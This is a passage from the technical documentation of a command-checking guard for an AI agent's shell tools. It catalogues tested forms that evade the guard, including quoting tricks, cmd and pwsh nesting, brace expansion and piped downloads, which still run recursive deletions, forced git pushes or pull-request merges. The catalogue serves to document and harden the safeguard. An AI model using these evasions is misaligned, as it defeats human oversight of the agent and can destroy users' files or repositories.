  group. The readings above read the script of `cmd` only as cmd text, where `('--force')`
  is no group. After every other reading of the call, the readings of a text as its shell
  reads it included, the guard finds the name `powershell` or `pwsh` wherever it stands in cmd text, in any case,
  with `.exe` or a folder, with `^` or `"` between its letters, whatever comes before it
  (cmd's `call`, `start`, `if`, `for ... do`, a nested `cmd /c`, a delimiter, a `(` or `@`),
  reads the rest of that cmd command (cut at `&`, `|` and a line end outside double quotes,
  but not at the `&` of a redirection that duplicates a handle, `2>&1`, `>&2`, with every `^`
  read as cmd reads it) as the program's command line, split into words as a Windows program
  splits them (at blanks and tabs outside double quotes), and reads it as that program's
  command line in PowerShell syntax: `cmd /c "pwsh -c git push ('--force') origin main"` and
  `cmd /c "call pwsh -c git push ('--force') origin main"` are denied. The cmd text is also
  read with its redirections taken out, as cmd takes them out of the line, the file a
  redirection names with it (`cmd /c "2>&1pwsh -c git push ('--force') origin main"`, and
  `cmd /c "pwsh -c git push 2>#x ('--force') origin main"`, where PowerShell would read `#x`
  as the start of a comment: measured, real cmd takes `2>#x` out and creates `#x`), and, when
  it begins with a double quote, without its first and last double quote, which `cmd /c`
  drops (a `&` between two inner quotes is then quoted: `cmd /c --% "pwsh -c "'&'" ; git
  push ('--force') origin main"` with the PowerShell tool). When it holds a double quote, it
  is also read as Git Bash hands it to cmd: Git Bash writes each `"` as `\"` inside the
  quotes it adds around the word, which `cmd /c` drops, and pwsh reads `\"` as a quote that
  is a character of the word (`cmd //c 'pwsh -NoProfile -c "#" ; git push ('\''--force'\'')
  origin main'` runs the push, where the text as written makes `#` a comment: measured with
  real Git Bash, cmd and pwsh 7). The guard has cmd's script as words, without the double
  quotes the calling program puts around a word with a blank on cmd's command line, inside
  which cmd ends no command at a `&` or `|`: when its words hold a `&`, `|`, `<`, `>`, `^`
  or a line end, the script is also read as Git Bash and PowerShell build that line (measured with a program named `cmd.exe` that prints its
  command line: Git Bash quotes a word that is empty or holds a blank, a line end or a
  double quote, writes each `"` in it as `\"` and doubles the backslashes before one, as
  PowerShell 7 does with `$PSNativeCommandArgumentPassing` set to `Standard`; pwsh 7 in its
  default mode and Windows PowerShell 5.1 hand `cmd.exe` its words the legacy way, dropping
  an empty word and quoting a word with a blank outside an odd number of double quotes
  before it, its quotes as they are), each form with either tool:
  `cmd //c call pwsh -NoProfile -c "'a & b'; git push ('--force') origin main"`, which runs
  the push (measured with real Git Bash, cmd and pwsh 7), is denied. With the PowerShell
  tool, what follows the stop-parsing token `--%` to the end of its line (and what follows a
  `/c`, `/k` or `/r` in it) is read as cmd text too, quotes included, as PowerShell hands it
  on, when it is given to cmd: the first word of its command (after the last `;`, `|`, `&`,
  `(`, `{`, `=` or line end outside quotes, past the call operators `&` and `.`) names
  `cmd`, or is a variable, whose value the guard does not read. Given to another program
  (`git commit --% -m "..."`) it is not read so. When the cmd text before the
  name (an earlier cmd command, or the same one before the name) holds `cd`, `chdir`,
  `pushd` or `popd`, the line is read in a directory the guard is unsure of, as after a `cd`
  it cannot follow: `cmd /c "cd /d C:\ & pwsh -c Remove-Item -Recurse -Force ('Windows')"`
  is denied (pwsh starts in the directory cmd moved to: measured). All of this was measured
  with real cmd.exe, real pwsh 7 and a program that prints its arguments standing for `git`.
  It can only add a denial or a question (a name that cmd only prints is read so too: see
  "Known false denial"). What stays: cmd's variables (`%x%`, `!x!`) in that line are not
  expanded; the line another program builds for cmd (Python's `subprocess`, a program given
  cmd's command line whole) is not modeled beyond the forms above; a `--%` given to cmd
  through an alias or a command that is not its first word (`Start-Process`) is not read as
  cmd text, nor one given to cmd named in a form the guard does not take for cmd or a
  variable (`& ${env:ComSpec} /c --% ...`, `& (gcm cmd) /c --% ...`, `& <#x#> $c /c --% ...`),
  and the guard takes the text after a `--%` to the end of its line, where pwsh ends it at a
  `|` or `&&`, so a `--%` given to cmd after an earlier one on the same line is not read
  either (`whoami --% x | & $env:ComSpec /c --% "pwsh -NoProfile -c "'&'" ; git push
  ('--force') origin main"` is allowed: measured, the push runs with `--force`); cmd drops
  every carriage return of its line, inside quotes too, and the guard does not, so a name
  split by one (`p` CR `wsh`) is not found (measured: cmd runs pwsh; the same holds for any
  command cmd runs, `git push --for` CR `ce`, outside this reading); `cmd /c`'s exception that
  keeps both outer quotes (exactly two quotes, no special character between them, a program
  name inside) is not modeled, the text is read both ways; a change of directory is not
  followed to its target, so a deletion after it is judged as in a directory the guard does
  not know; the directory that `start /d` gives the program it starts is not followed
  either (the command line of `cmd /c "start /b /d C:\ pwsh -c ..."` is read in the
  directory cmd is in); the line is split by pwsh 7's rules for `powershell` too, while
  Windows PowerShell 5.1 reads `""` inside double quotes as a quote that also closes them
  (measured: `powershell -NoProfile -c "Write-Output 'A ""B"" C'"` prints `A "B C` in 5.1,
  `A "B" C` in pwsh 7), so `cmd /c 'powershell -NoProfile -c "echo "" #"""" ; git push
  --force origin main ; #"'` is allowed where 5.1 runs the push (the same without cmd); and past its own budget (`MAX_CMD_HANDED`, see "Commands the guard
  does not analyse") the rest is not read and rule 8 asks.
- **PowerShell words hidden in an expression.** A group that is not literal gives the
  command words the guard does not read: an operator other than `+` and `,`
  (``git reset ("--{0}" -f 'hard')``), a variable, a number or a command inside it, or a
  cast to a type the guard does not name (`[System.Collections.Generic.List[string]]`).
  Such forms pass every rule. Rule 9
  reads such an expression in a `gh api` or `glab api` call only as a sign that the call
  may hold any option, which makes the query of a GraphQL call unreadable (see "Merging or
  approving a pull request is asked, not denied").
- **Windows PowerShell 5.1 and a native word with quotes and blanks.** 5.1 wraps such a word
  in double quotes on the program's command line without escaping the quotes inside it, so
  the program may split it into several words (`'x" "--force'` can reach `git` as `x` and
  `--force`). The guard drops the quotes of such a word but keeps it one word.
- **Brace expansion.** Bash expands `{a,b}` into several words before the command runs; the
  guard reads the word as written: `git reset {--hard,}`, `gh pr {merge,} 1`,
  `gh pr review 1 {--approve,}` pass. Only rule 9 reads a brace expansion: in an endpoint,
  as a part that may be any text (`gh api -X PUT repos/o/r/pulls/1/{merge,}` is asked); in a
  word of `gh` or `glab` before the subcommand, as a word that may be options, read both as
  a switch and as an option that takes the next word (`gh {-R,o/r} pr merge 1` is asked);
  and in a word of `gh api` or `glab api` that is not the value of an option, as a sign that
  the call may hold any option, which makes the query of a GraphQL call unreadable.
- **Scripts read again.** A program that joins the words of its script with spaces and
  reads that text again can split a word that held a space: `eval rm -rf "x /"` runs
  `rm -rf x /`. The guard reads the script of `eval`, `cmd`, `powershell`, `pwsh` and
  `Invoke-Expression` as it has its words, and as the text rebuilt from them by joining
  them with spaces, split again; the script of `cmd` also with every `^` dropped. These
  readings approximate each program's own parser and do not replace it: what they miss is
  listed below, under "What the readings miss". An extra reading can only add a denial. A
  reading the same as one already made in the call, in the same directory and syntax and
  from as deep or shallower, is not made again, and each deletion target is judged once
  per directory in a call, whatever the number of readings that repeat it. How each
  program's script is found:
  - `eval`: its arguments, after a first `--`. `builtin` is read as a wrapper, so
    `builtin eval` is the same.
  - `trap`, with the Bash tool only (in PowerShell `trap { ... }` is a keyword): `-p`, `-l`
    and a first `--` are dropped, and with two or more arguments left the first is the
    script, unless it is `-` or empty (which resets the signals).
  - `cmd`: the words after the first `/c`, `/k` or `/r`, found anywhere in a word, as cmd
    finds it: after other switches (`/d/c`, `/q/c`, `/e:on/c`, `/t:0a/c`, `x/c`), as `//c`
    from Git Bash, and glued to the script (`/c"rd ..."`). The delimiters cmd skips after
    the switch (blanks, `,`, `;`, `=`) are dropped (`/c,rd` is `/c rd`). cmd also reads
    `^x` as `x`, inside quotes too, and drops a `^` that ends the text, so the text with
    every `^` dropped is read as well (`.gi^t` and `.git^` are `.git`). `rd` and `rmdir`
    take `//s` and `//q`, as Git Bash writes `/s` and `/q`, for their switches. The
    command lines it hands to `powershell` and `pwsh` are read last (see "The command line
    cmd hands to `powershell` or `pwsh`"), by what was measured with cmd.exe on Windows 11
    (code page 850), pwsh 7, Windows PowerShell 5.1 and a program that prints the words it
    gets: a vertical tab, a form feed and a no-break space end the word before, as a tab,
    `,` and `;` do, and start `pwsh` after `call`, `if`, `do` or at the start of a line;
    `\xff` does not; `=` does too, except after `if 1==1`; `pwsh.` is not run; `p"ws"h`,
    `p^wsh`, `call,pwsh`, `(@pwsh` and `start /b pwsh` are run; and pwsh 7 and
    `powershell` 5.1, behind no prefix, `call` and `if`, read `('--force')`,
    `@('--force')`, ``"--for`ce"`` and `'--for"ce'` as `--force`. When a `)` that may close
    a group of cmd follows the name, the line up to it is read too.
  - With the PowerShell tool, a stop-parsing token `--%` given to `cmd`, `powershell` or
    `pwsh` (PowerShell hands what follows it to the program as it is) is dropped in an
    extra reading of the command line: `cmd /c --% rd /s /q .git`. Only the first such
    token is dropped.
  - `powershell` and `pwsh`: an option is the same written `-x`, `/x` or `--x`, and with an
    en dash, an em dash or a horizontal bar in place of each `-` (`–c`, `––c`), as pwsh takes
    it (pwsh takes two dashes only when they are alike; the guard reads any two). The words
    from the first switch on (an option that takes no value and is not `-Command`, `-File`
    or an encoded command) are also read as a command, in the directories of the script,
    which can only add a denial. Any
    abbreviation of `-Command` starts the script, which is the rest of the command line;
    any abbreviation of `-File` means there is no script to read; the options known to take
    a value (`-ExecutionPolicy`, `-WindowStyle`, `-WorkingDirectory`, `-OutputFormat`,
    `-InputFormat`, `-ConfigurationName`, `-ConfigurationFile`, `-CustomPipeName`,
    `-SettingsFile`, `-PSConsoleFile`, `-Version`, by their abbreviations, and `-ep`, `-wd`,
    `-of`, `-if`) are skipped with their value, and the first word that is no option starts
    the script, since `-Command` is the default of `powershell` (`pwsh` takes that word as
    a `-File`; reading it as a command can only add a denial). The value of
    `-WorkingDirectory` (`-wd`, and abbreviations from `-wo`) is where `pwsh` runs the
    script: the script is judged as after a `cd` there, and when the guard cannot follow that directory
    (a variable, `-wd $d`) it is not sure of it, and a relative deletion is denied. Given
    several times, each distinct value is a directory the script is judged in (`pwsh` 7.7.1
    runs it in the last one; the guard does not rely on which), up to four: past four, the
    last four are kept and rule 8 asks, so a deletion that only an earlier one would make
    dangerous is asked about, not denied (`pwsh -wd .. -wd b -wd c -wd d -wd e -c
    'Remove-Item -Recurse -Force proj'`). An
    encoded command is not read (rule 8). What earlier versions read, the words after the
    first `/c` or `/k` given to cmd or after the first abbreviation of `-Command` wherever
    it is, is read too, in the directory of the command, so that no denial they made is
    lost.
  - `powershell` is Windows PowerShell 5.1 (elsewhere, an older `pwsh`): its command line is
    also read as 5.1 reads it, by a table measured on 5.1.26100. Its options are written
    `-x`, `/x` or with one dash of PowerShell (`–nop`); the ones that take a value are
    `-ExecutionPolicy` (from `-ex`, and `-ep`), `-WindowStyle` (from `-w`),
    `-WorkingDirectory` (from `-wo`, and `-wd`), `-OutputFormat` (from `-o`, and `-of`),
    `-InputFormat` (from `-i`, and `-if`) and `-ConfigurationName` (from `-config`); the
    switches are `-NoProfile` (from `-nop`), `-NoLogo` (`-nol`), `-NonInteractive`
    (`-noni`), `-NoExit` (`-noe`), `-Sta` (`-st`), `-Mta` (whole), `-ImportSystemModules`
    (`-imp`), and `-ServerMode` (`-s`), `-SocketServerMode` (`-so`),
    `-NamedPipeServerMode` (`-nam`) and `-Help` (`-h`, `-?`), which run nothing and are read
    as switches. `-Version` (from `-v`) and `-PSConsoleFile` (from `-p`), written with one
    dash, take a value as the first word of the line only. Any other option starts the
    command, as the first word that is no option does: `-SettingsFile`,
    `-ConfigurationFile`, `-CustomPipeName`, `-Login`, `-Version` and `-PSConsoleFile` after
    the first word, the abbreviations 5.1 does not know (`-n`, `-m`, `-con`, `-confi`,
    `-im`), `--x` and `-x:y`. So `powershell -SettingsFile "x;Remove-Item -Recurse -Force
    C:\"`, `powershell -p cons.psc1 "Remove-Item -Recurse -Force C:\"` and `powershell
    -NoProfile -ep "'" -Login -ep "x;Remove-Item -Recurse -Force C:\ #'"` run `Remove-Item`
    and are denied. 5.1 compares the names of its options in ASCII letters: `-wor\u212a`,
    with the Kelvin sign, is no `-WorkingDirectory` there, and starts the command. To read
    a word as an option, 5.1 trims its blanks (`" -c"` is `-c`, a tab and a no-break space
    too; the words of the command are not trimmed) and skips an empty word; `pwsh` trims
    them too (and does not skip an empty word), and a line of `powershell` or `pwsh` is also
    read with its words so trimmed, at the end of the call as the reading of 5.1 below. 5.1 takes the value of
    `-WorkingDirectory` and does
    nothing with it: this script is judged in the directory of the command (and when the guard
    cannot follow that directory, after `cd "$X"`, it is not sure of it, and a relative
    deletion is denied, as in the other scripts handed on). It is read once
    every other reading of the call is made, so it takes no part of the budget of
    `MAX_RESPLIT` from them, and it can only add a denial or a question. `pwsh` is read as
    PowerShell 7 alone (`pwsh -SettingsFile 'x;...'` reads that text as a file). A function
    or an alias in the same line that names `powershell` as `pwsh` is not followed (see
    below). Not measured: other builds of 5.1, and the abbreviations of each option between
    those listed, which are taken to follow the same rule.
  - `Invoke-Expression` and `iex`: their arguments, after the leading common parameters of
    PowerShell and an abbreviation of `-Command`, in any order; with `-Command:TEXT` (or
    `-c:TEXT`), the rest of that word is the script. The common parameters are known by
    any beginning of their names and by their aliases: the switches `-Verbose` (`-vb`) and
    `-Debug` (`-db`), and `-ErrorAction` (`-ea`), `-WarningAction` (`-wa`),
    `-InformationAction` (`-infa`), `-ErrorVariable` (`-ev`), `-WarningVariable` (`-wv`),
    `-InformationVariable` (`-iv`), `-OutVariable` (`-ov`), `-OutBuffer` (`-ob`) and
    `-PipelineVariable` (`-pv`) and `-ProgressAction` (`-proga`), which take the next word
    as their value unless it is glued to them (`-ea:0`). A colon followed by a space gives
    the value as the next word, to a switch too (`-ea: 0`, `-Verbose: $true`), and an en
    dash, an em dash or a horizontal bar is read as the dash of a parameter (`–Verbose`), as
    PowerShell reads them: `iex -ea 0 'Remove-Item -Recurse -Force .git'` and
    `iex -ea: 0 'Remove-Item -Recurse -Force .git'` are denied. A `--` among them, written
    with any two of those dashes (`––`, `–-`), ends the parameters: what follows is the
    script (`iex -- 'Remove-Item -Recurse -Force .git'` is denied).
  - What the readings miss (allowed): delimiters between the arguments of `rd`
    (`cmd /c rd,/s,/q,C:\`, and `rd /s /q x,C:\`, where cmd reads `x` and `C:\`); a
    backtick inside a cmd script, which the guard reads with PowerShell's rules as an
    escape and cmd as a plain character (`cmd //c 'rd /s /q build` .git'` is read as one
    target, ``build` .git``, where cmd deletes ``build` `` and `.git`); PowerShell's
    dot-sourcing (`. Remove-Item -Recurse -Force C:\`); pipeline input to `Remove-Item`
    (`'.git' | Remove-Item -Recurse -Force`); the
    words cmd reads before a command (`cmd /c @rd /s /q C:\`, `cmd /c if 1==1 rd /s /q C:\`,
    `cmd /c call rd /s /q C:\`); and PowerShell's default parameter values
    (`$PSDefaultParameterValues["Remove-Item:Recurse"]=$true; Remove-Item C:\ -Force`, a
    deletion the guard reads as not recursive).
- **Programs that run another command.** A command is read after `sudo`, `doas`, `env`,
  `command`, `builtin`, `exec`, `time`, `nohup`, `timeout`, `nice`, `ionice`, `stdbuf`, `setsid` and
  `xargs`, named by a path too. The guard skips their options, and the value of an option
  that takes one as a separate word: it knows those options by a fixed list (GNU coreutils,
  util-linux, findutils, sudo and doas, plus `-J`, `-R` and `-S` of the BSD `xargs` and
  `-P` of the BSD `env`), and takes any abbreviation of a long one for it
  (`timeout --sig KILL`). Whether such an option really takes the next word is not certain:
  the tool at hand may not have it (GNU `xargs` has no `-S`), getopt accepts an
  abbreviation only when it is not ambiguous (`sudo --p` is refused), and the command line
  may be malformed (`timeout --signal KILL` with no duration). So the guard reads the next
  word both as the value and as the command, and applies the rules to every reading:
  `xargs -S git push --force` and `sudo --p rm -rf /` are denied. After `--` the next word
  is the command, and a word that starts with `-` there is also still read as an option.
  A `cd`, `pushd` or `popd` changes the directory the guard works from only when every
  reading has it and no wrapper before it is a program (see "Known false denial").
  What still hides the command: an option that
  is not in the list and takes a separate value (`sudo --zzz x git push --force`: `x` is
  read as the command word), and a duration that `timeout` is not given
  (`timeout git push --force`: `git` is read as the duration).
  `env -S "git push --force"` (`--split-string`) is not read either: the command is
  inside one string. After anything else that runs its
  arguments a command is not read: `watch`, `strace`, `busybox`, `find -exec`, `parallel`,
  `ssh host`, `docker exec`, `script -c`, `coproc`, a shell function or an alias. With
  `xargs`, the arguments that arrive on its input are unknown (`echo / | xargs rm -rf` is
  allowed).
- **ANSI-C quotes** (`$'...'`) are read as plain single quotes: `rm -rf $'/'` is allowed,
  and after `$'it\'s'` the guard and the shell disagree on where the quote ends. The
  here-document detection does know them.
- **Here-documents.** A `<<WORD` inside quotes, in a comment or inside `$(( ))` or `(( ))`
  (where it is a shift) hides nothing: the lines after it are analysed. The body of a real
  here-document is data and is skipped, also when the command is `bash <<EOF`, which runs
  it. The guard starts the body where bash does: after the line that ends the command, not
  inside a quote or a substitution that the opening line leaves open, and not after a line
  that ends in a backslash. What it still gets wrong, all checked against bash:
  - **Lines that run and are skipped.** A newline inside an unquoted `${...}` on the opening
    line (`cat <<EOF; echo ${x:-a` / `b}; <command>` / body / `EOF`): bash starts the body
    after the second line, the guard after the first, so the command on the second line is
    not analysed. A shift written with a blank or an operator after its right operand, in
    arithmetic that is not `$(( ))` or `(( ))` (`$[ 1 << EOF ]`, `a[1 << EOF ]=5`,
    `${a[1 << EOF ]}`, `${x:1 << EOF }`), when a later line is exactly that operand: the
    lines between are skipped. Written without the blank (`$[1<<EOF]`) it is not taken
    for a here-document.
  - **Lines that are data and are analysed** (a false denial, and a quote in them can hide
    what follows): the body of a here-document whose delimiter is not one plain word
    (`<<EOF-1`, `<<"E OF"`, `<<E\OF`, `<<$X`), and of one with no terminator line, which
    bash reads to the end of the command.
  - A backslash before a Windows line ending (CR LF) is read as joining the two lines,
    which is what Git Bash was seen to do. A bash that keeps the CR would end the line
    there; that case has not been run.
- **Line continuation.** A backslash at the end of a line joins it to the next one, in the
  middle of a word too (`git pu\` / `sh --force` is denied). Inside double quotes the
  reading of earlier versions keeps the two characters in the word; the reading of Bash
  text as bash reads it (see "Text read as its shell reads it") removes
  them, so `git push "--for\` / `ce"` is denied. With the PowerShell tool the continuation
  is the backtick, and the guard takes it as the end of the word.
- **The command line of PowerShell.** `-co` is read as an abbreviation of `-Command`, as
  Windows PowerShell 5.1.26100 takes it. For `pwsh`, an option that is not in the guard's
  list and takes a value hides the command that follows it: the value is read as the
  command and the real command as its arguments. For `powershell`, the table of 5.1 is
  read too, in which every option it does not know starts the command. With the Bash tool,
  the line of `cmd`, `powershell` and `pwsh` is also read as Git Bash hands it to a Windows
  program, where a word that begins with `//` loses one slash (`powershell //ep Bypass
  "..."` runs its script: measured with Git for Windows, MSYS 3.6.6, and 5.1.26100). Git
  Bash keeps `//a/b` as it is, and converts nothing under `MSYS_NO_PATHCONV=1` or
  `MSYS2_ARG_CONV_EXCL`; the guard converts every such word, which can only add a denial
  (also on Linux and macOS, where nothing is converted). A single `/x`, which Git Bash
  turns into a path, is still read as an option.
- **The command line of cmd.** Variables (`%var%`) and `set` are not modelled: a target
  built from them is not seen. Single quotes are plain characters in cmd, but the guard
  reads them as quotes, so a blank inside them separates two words for cmd and not for the
  guard: `cmd /c "rd /s /q ' .git"` is allowed.
- **Programs that run a script the guard does not look for.** These run their text as a
  command and are allowed: a script on the input of a shell (`echo 'rm -rf /' | bash`,
  `bash <<< '...'`), `source <(echo ...)`, `su -c '...'`, `flock <file> -c '...'`,
  `Start-Process cmd -ArgumentList '/c ...'`, `[scriptblock]::Create('...').Invoke()`, and
  `& {Remove-Item ...}` with the braces glued to the words.
- **Other forms found by review and not followed.** All of them are allowed today, and each
  was seen to run the command, or to give the word, in the shell named (Git Bash 5.2, and
  both pwsh 7 and Windows PowerShell 5.1):
  - Bash: a script after `--` (`bash -c -- "git push --force origin main"`); an empty
    substitution inside a word in double quotes (``git push "--for``ce"``); and, with
    `extglob` on, a pattern that gives the name of an existing file, or that a program
    handed the pattern matches itself (`bash -O extglob -c '... pulls/1/@(merge)'`: with
    no such file, bash hands the pattern on as it is written).
  - PowerShell, a command where the guard does not look for one: after `return` and `throw`
    (`return git push -f origin main`), as a value of a hashtable
    (`@{a = git push -f origin main}`), and dot-sourced (`. git push -f origin main`).
  - PowerShell, a word built by a substitution inside double quotes
    (`git push "--fo$('rce')" origin main`).
  - PowerShell text the guard bounds otherwise than its tokenizer: a `#` or a `<#` glued
    after a word is no comment (`Write-Output a#'`), a `@'` glued after a word opens no
    here-string (``Write-Output `;@'``), and a backtick glued after the name of a parameter
    escapes nothing, so the line ends there (``Write-Output -a` ``). The lines after them
    run, and the guard takes them for text or for arguments.
  - A change of directory the guard does not follow, before a relative deletion: `cd` inside
    `eval`, `trap` or `Invoke-Expression` or after `builtin` (`eval cd ..; rm -rf proj`); in PowerShell, in
    the block of a keyword (`if (1) {cd ..}`), dot-sourced (`. cd ..`) or with its directory
    from the pipeline (`'..' | Set-Location`); in cmd, glued to the dots (`cd..`) or by
    naming a drive (`D:`, the one form of this list that was not run: there was no second
    drive at hand).
  - A download that reaches `pwsh -` dot-sourced (`irm ... | . pwsh -`), from a group
    (`(irm ...) | pwsh -`), or by a process substitution (`pwsh - < <(curl ...)`).

The next lists are recursive forced deletions that are allowed today.

Bash:

- `rm -rf $DIR`, `rm -rf "$(cat list)"`, `rm -rf $OLDPWD`, `D=$PWD; rm -rf $D`,
  `rm -rf $(git rev-parse --show-toplevel)`, `rm -rf "$(realpath .)"`: a target the guard
  cannot resolve is allowed. It resolves only the home (`~`, `$HOME`, `${HOME}`,
  `$USERPROFILE`, `%USERPROFILE%`, `$env:USERPROFILE`, `$env:HOME`) and the working
  directory (`$PWD`, `${PWD}`, `$(pwd)`, `` `pwd` ``, `%CD%`).
- `rm -rf ${PWD:-a b}` (not quoted, with a blank inside the braces),
  `rm -rf "${PWD:-${X}}"` (a `}` inside the braces), an expansion with more than 200
  characters between the name and the `}`, and `rm -rf ${!PWD}`: the guard does not
  recognize these as an expansion of `PWD` or of the home, and takes them for a target it
  cannot resolve. Every `${PWD...}`, `${HOME...}` and `${USERPROFILE...}` it does recognize
  is read as the directory, as a path above it or, for two forms of `${PWD...}`, as what
  it gives (see "Known false denial").
- `rm -rf "${PWD:+build}"/*` and `rm -rf "${PWD##*/}"/*` in a shell where `PWD` is not set
  or is empty: both expansions are then empty and the target is `/*`. The guard reads
  every form of `$PWD` as the directory of the session.
- `rm -rf us*` from a session in `/home`, when the home is `/home/user`: a pattern
  that matches the home or the project. Only the whole content (`<directory>/*`) is
  recognized. Outside the project such a path is denied like any other.
- The home is the one of the user the guard runs as: what `HOME` and `USERPROFILE` name in
  its environment. Another user's home, or the same home reached through a link or under
  another name of the path, is an ordinary path.
- From a session started in the home, or in a directory that holds it, what is below the
  home is inside the project: `rm -rf ~/Documents` is allowed there. From a session started
  in a drive root (`C:\`), everything on the drive is, except the home and the directories
  that hold it.
- `cd "$DIR" && rm -rf build`: after a `cd` the guard cannot follow, a relative target is
  allowed wherever that directory is. It is denied only when it would be the home, the
  project or a directory that holds one of them had the `cd` failed
  (`cd "$DIR" && rm -rf user` from a session in `/home`).
- `rm -rf ~+`, `rm -rf ~-`, `rm -rf ~user/x`: tilde expansions other than the plain home.
- `cd && rm -rf Documents`: a bare `cd` goes home; the guard takes the directory as unknown.
- `rm -rf .{git,x}`: `.git` reached through brace expansion.
- `rm -rf GIT~1`: `.git` under its Windows 8.3 short name.
- `rm -rf .[^.]*`: dot-globs that match `.git`.
- `rm -rf $'/'`: ANSI-C quoted targets (above).

PowerShell:

- `Remove-Item -Recurse -Force (Get-Location)`: a target in a group that is not literal
  (`('.git')` and `@('.git')` are read; see "Text read as its shell reads it").
- `Remove-Item -Recurse -Force -LiteralPath:<abs>`: a value glued to its parameter.
- `Remove-Item -Recurse -Force FileSystem::<abs>`: a path with its provider prefix.
- `Remove-Item –Recurse –Force C:\`: the parameters of a deletion written with an en dash,
  an em dash or a horizontal bar, which PowerShell takes for `-`. The guard reads those
  dashes only in the options of `powershell` and `pwsh` and the parameters
  `Invoke-Expression` takes before its script.

cmd.exe:

- `rd/s/q .git`: switches glued to the command name.
- `rd /s /q .git::$INDEX_ALLOCATION`: `.git` named through its NTFS stream.

The list is what review has found so far, not a complete one.

Downloaded code that rule 6 lets through:

- An interpreter that is not in its list (`bash`, `sh`, `zsh`, `dash`, `ksh`, `mksh`, `ash`,
  `fish`, `python`, `node`, `perl`, `ruby`, `pwsh`, `powershell`, `iex`): `curl x | php`,
  `| lua`, `| tclsh`, `| busybox sh`.
- `ruby -e "$(curl ...)"`, `python -c "$(curl ...)"`: the substitution is recognized only in
  the script of a shell or of `eval`.
- In such a script, and in the command itself, `$(curl ...)` is recognized at the start of
  the script and as a command of its own (`bash -c "set -e; $(curl ...)"`, `$(curl ...)`).
  As an argument, in an assignment or inside quotes it is not
  (`bash -c "echo ok; x=$(curl ...)"`, `bash -c "true && \"$(curl ...)\""`), although
  between double quotes the outer shell pastes the downloaded text into the script. Nor is
  it when the download is not the first command of the substitution
  (`$(cd /tmp; curl ...)`).
- `curl x | source /dev/stdin`, a download to a file that is then run, and a downloader
  that is not `curl`, `wget`, `iwr`, `irm`, `Invoke-WebRequest` or `Invoke-RestMethod`.
- `curl x | pwsh -c '$input | iex'`: a script that runs its input itself. Whether
  `powershell` and `pwsh` run their input is read by their own option tables (that of 5.1
  too for `powershell`; the line as written, trimmed and, with the Bash tool, as Git Bash
  hands it over): `-Command -`, `-File -`, a first word `-` that is no option, no script at
  all, or `-NoExit` (`-noe` and longer), after which the input is run too; that switch is
  looked for in every word, the script's included (a false denial when a script names it). A pipe into `powershell -SettingsFile x -` is denied by the table of `pwsh`,
  where 5.1 runs no input (a false denial).

Git commands that discard work and are allowed today, without a question:

- `git reset --har`, `git checkout --forc`, `git switch --discard`: git accepts any
  unambiguous abbreviation of a long option; the guard knows the full names only.
- `git checkout <branch> -- <a folder>`, `git restore <a folder>`: only the whole tree
  (`.`, `:/`, `*`) is recognized.
- `git checkout -p`, `git reset --merge`, `git read-tree -u --reset`, `git worktree remove
  --force`, `git branch -D`: not in the rule.
- An alias (`git co -f`) or `git -c alias.x=...`: the guard reads the name of the subcommand
  as it is written.

Merges and approvals that rule 9 lets through:

- A plain `git push` to `main` or `master`, not forced (a forced one is denied by rule 3).
  It publishes on the target branch as a merge does; the owner decided to leave it
  allowed, and branch protection on the forge is the barrier.
- GitLab push options that merge or turn on auto-merge
  (`git push -o merge_request.merge_when_pipeline_succeeds`,
  `-o merge_request.auto_merge`).
- The tools of an MCP server that merge or approve: the guard sees shell commands only
  (`Bash` and `PowerShell`, and the `Read` tool for rule 7).
- An alias of `gh` or `glab` (`gh alias set m 'pr merge'`, then `gh m 1`;
  `glab alias`) and an extension of `gh` (`gh <extension>`): the guard reads the name of
  the subcommand as it is written.
- An option that comes from an expansion in `gh pr review` or `glab mr create`
  (`gh pr review 1 $(echo -a)`, `glab mr create "$(echo --auto-merge)"`): only `gh api` and
  `glab api`, and the words before the subcommand, read an expansion as possible options;
  reading it so in a review would ask for every review whose number is in a variable
  (`gh pr review "$PR" -c -b x`).
- A GraphQL call whose query is read although an option of it comes from a variable
  written without quotes as the value of an option `gh api` or `glab api` knows, which the
  shell splits into several words (`gh api graphql -f query='{viewer{login}}' -H $H` with
  `H='x -Fquery=@q.graphql'`), or from a PowerShell variable that holds an array, which
  PowerShell hands on as several words: the value of an option the guard knows is read as
  one word.
- An endpoint that is wholly an expansion, or whose whole path is one, with no character of
  the path of an act written as text: `gh api -X PUT "$E"`, `curl -X PUT "$URL"`,
  `curl -X PUT "https://api.github.com/$P"`, `irm -Method Put $u`, an endpoint given by a
  PowerShell expression (`gh api -X PUT ("repos/o/r/pulls/1/merge")`), which leaves no word
  in its place, and a subcommand in a variable (`gh pr $SUB 1`). Asking there would ask for
  every call to a URL in a variable.
- An expansion that holds a `?` or a `#` (the start of a query or a fragment) or a dot
  segment (`..`): an expansion is read as any text without `?` and `#`, so
  `repos/$X/issues` with `X='o/r/pulls/1/merge?'`, or `repos/o/r/issues/$X` with
  `X='../pulls/1/merge'` where the client or the server removes dot segments, pass.
- A number of a pull request, a merge request or a review written as text with characters
  other than digits and those of a `%` escape (`%` and the hex digits `a` to `f`), in an
  endpoint that also holds an expansion or a placeholder: such a word is not read as a
  number. GitHub reads a number by its leading digits (`pulls/1x` is pull request 1,
  measured on api.github.com), so `gh api -X PUT "repos/$R/pulls/1x/merge"` passes. Reading
  any segment as a number would ask for everyday reads such as
  `gh api "repos/$R/pulls/comments/$ID"` (a review comment by its number), and
  `repos/$R/pulls/branches/$X` is allowed. Written without an expansion
  (`repos/o/r/pulls/1x/merge`), the path is read as it is, and any segment there is a number.
- A URL or a query held in a file: `curl -K config`, `wget -i urls.txt`,
  `curl -d @q.json https://api.github.com/graphql`. The GraphQL endpoint is asked through
  a downloader only when the command itself names a mutation.
- A mutation name split by an escape other than `^`, `` ` ``, `\`, `'` and `"`, the
  characters dropped before the names are looked for: `merge$""PullRequest` passes. So does
  an escape the server decodes, such as the `\u` escape of JSON
  (`curl https://api.github.com/graphql -d '{"query":"mutation{merge\u0050ullRequest(...)}"}'`),
  and one that ANSI-C quoting decodes into a line continuation
  (`bash -c $'gh api graphql -f query="mutation{merge\\\nPullRequest(...)}"'`).
- A shell or PowerShell variable named by a letter inside a double-quoted GraphQL query
  (`gh api graphql -f query="mutation{merge$M(input:{}){x}}"`): a `$` followed by a letter
  is read as a GraphQL variable (`query($n:Int!)`), not as a part the shell replaces.
- An endpoint that the downloader or `gh api` rewrites before it sends it: a set of one
  element in the URL globbing of `curl` (`.../pulls/1/{merge}`; a range, `merg[e-e]`, and a
  set with a comma are read as patterns) and the removal of dot segments
  (`.../pulls/1/x/../merge`, through `gh api` too) spell the endpoint otherwise, and the
